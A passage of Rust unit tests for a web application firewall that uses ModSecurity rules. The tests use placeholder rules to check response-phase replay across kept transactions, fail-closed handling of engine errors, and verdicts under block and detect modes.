        let rules = wafi_common::scratch::Scratch::file("wafi-kept-resp", "conf");
        std::fs::write(
            &rules,
            "SecRuleEngine On\n\
             SecRequestBodyAccess On\n\
             SecResponseBodyAccess On\n\
             SecResponseBodyMimeType text/plain\n\
             SecRule REQUEST_HEADERS:X-Bad \"@streq 1\" \"id:920100,phase:1,deny,status:403,severity:'CRITICAL'\"\n\
             SecRule ARGS:q \"@contains attack\" \"id:942100,phase:2,deny,status:403,severity:'CRITICAL'\"\n\
             SecRule ARGS:q \"@contains watch\" \"id:13,phase:2,pass,nolog,setvar:tx.watch=1\"\n\
             SecRule RESPONSE_HEADERS:X-Leak \"@streq 1\" \"id:950100,phase:3,deny,status:502,severity:'CRITICAL'\"\n\
             SecRule TX:watch \"@eq 1\" \"id:951100,phase:4,chain,deny,status:500,severity:'CRITICAL'\"\n\
             SecRule RESPONSE_BODY \"@contains secret\" \"\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig::bare(vec![rules.to_path_buf()]), 1 << 20, "").unwrap();
        std::fs::remove_file(&rules).unwrap();
        let form = ("content-type", "application/x-www-form-urlencoded");
        let mut seen = std::collections::HashSet::new();
        for bad_header in [false, true] {
            let h = if bad_header {
                headers(&[form, ("x-bad", "1")])
            } else {
                headers(&[form])
            };
            for (method, body) in [
                ("GET", &b""[..]),
                ("POST", b"q=books"),
                ("POST", b"q=attack"),
                ("POST", b"q=watch"),
            ] {
                let req = head(method, "/p", &h);
                for (leak, resp_body) in
                    [(false, &b"fine"[..]), (false, b"a secret"), (true, b"fine")]
                {
                    let rh = if leak {
                        headers(&[("content-type", "text/plain"), ("x-leak", "1")])
                    } else {
                        headers(&[("content-type", "text/plain")])
                    };
                    let replayed = waf.check_response(&req, body, 200, &rh, resp_body, None);
                    seen.insert(replayed.as_ref().map(|v| v.rules.clone()));
                    // Phase 1 kept, the body phase run on it, then the response.
                    let (_, pending) = waf.check_head_keeping(&req);
                    waf.check_body_after(&req, body, Some(&pending));
                    let kept = waf.check_response(&req, body, 200, &rh, resp_body, Some(&pending));
                    assert_eq!(kept, replayed, "{method} {body:?} {bad_header} {leak}");
                    assert!(pending.0.lock().unwrap().is_none(), "taken");
                    // Phase 1 kept, no body phase: the response check runs it.
                    let (_, pending) = waf.check_head_keeping(&req);
                    let kept = waf.check_response(&req, body, 200, &rh, resp_body, Some(&pending));
                    assert_eq!(kept, replayed);
                    if body.is_empty() {
                        let (_, pending) = waf.check_body_keeping(&req);
                        let kept =
                            waf.check_response(&req, body, 200, &rh, resp_body, Some(&pending));
                        assert_eq!(kept, replayed);
                    }
                    // Another request's transaction is not used.
                    let other = head(method, "/other", &h);
                    let (_, pending) = waf.check_body_keeping(&other);
                    let kept = waf.check_response(&req, body, 200, &rh, resp_body, Some(&pending));
                    assert_eq!(kept, replayed);
                }
            }
        }
        // Every rule of the response phases was reached.
        for rule in ["950100", "951100"] {
            assert!(
                seen.iter().flatten().any(|r| r.iter().any(|id| id == rule)),
                "{rule}: {seen:?}"
            );
        }
        assert!(seen.contains(&None));
    }

    /// A request phase the engine could not evaluate is refused, not let
    /// through uninspected: a protocol value with a name `wafi-modsec` does
    /// not know (a guard's bug) makes `add_protocol_value` fail, in the
    /// whole-request and the kept-transaction paths alike.
    #[test]
    fn request_phases_fail_closed_on_engine_errors() {
        let waf = Waf::load(&WafConfig::bare(vec![]), 1 << 20, "").unwrap();
        let h = headers(&[("content-type", "application/json")]);
        let req = head("POST", "/graphql", &h);
        let body = br#"{"query":"{ user(id: 1) { name } }"}"#;
        let known = [("GQL_ARG:user.id".to_string(), "1".to_string())];
        let unknown = [("NOT_A_COLLECTION:x".to_string(), "1".to_string())];
        let refused = Some(Verdict {
            detect_only: false,
            challenge: false,
            status: 403,
            rules: vec![ENGINE_ERROR.to_string()],
            variables: Vec::new(),
            findings: Vec::new(),
        });
        assert_eq!(waf.check_body_with(&req, body, &known), None);
        assert_eq!(waf.check_body_with(&req, body, &unknown), refused);
        let (first, pending) = waf.check_head_keeping(&req);
        assert_eq!(first, None);
        assert_eq!(
            waf.check_body_after_with(&req, body, Some(&pending), &unknown),
            refused
        );
        // Not an attack rule: no CRS bookkeeping filter drops it.
        assert!(!attack_rule(ENGINE_ERROR));
    }

    /// The engine-error verdict goes through the scope's mode like any
    /// other: refused in `block`, recorded only in `detect`.
    #[tokio::test]
    async fn engine_error_verdicts_follow_the_scope_mode() {
        let app = crate::App::new(crate::config::Config::default(), "admin".into()).unwrap();
        let ctx = crate::security::RequestContext {
            ip: "198.51.100.7".parse().unwrap(),
            ..Default::default()
        };
        let verdict = engine_error("unknown variable");
        let uri: wafi_http_types::Uri = "/graphql".parse().unwrap();
        let h = HeaderMap::new();
        let request = ("POST", &uri, &h);
        let (tag, denial) = crate::edge_guard::waf_verdict(
            &app,
            &ctx,
            (Mode::Block, None),
            &verdict,
            request,
            "test",
        )
        .await;
        assert_eq!(tag, "block:engine-error");
        assert_eq!(denial.map(|d| d.status), Some(403));
        let (tag, denial) = crate::edge_guard::waf_verdict(
            &app,
            &ctx,
            (Mode::Detect, None),
            &verdict,
            request,
            "test",
        )
        .await;
        assert_eq!(tag, "detect:engine-error");
        assert_eq!(denial, None);
        assert_eq!(
            app.metrics
                .waf_rules
                .with_label_values(&[ENGINE_ERROR])
                .get(),
            2
        );
    }
}
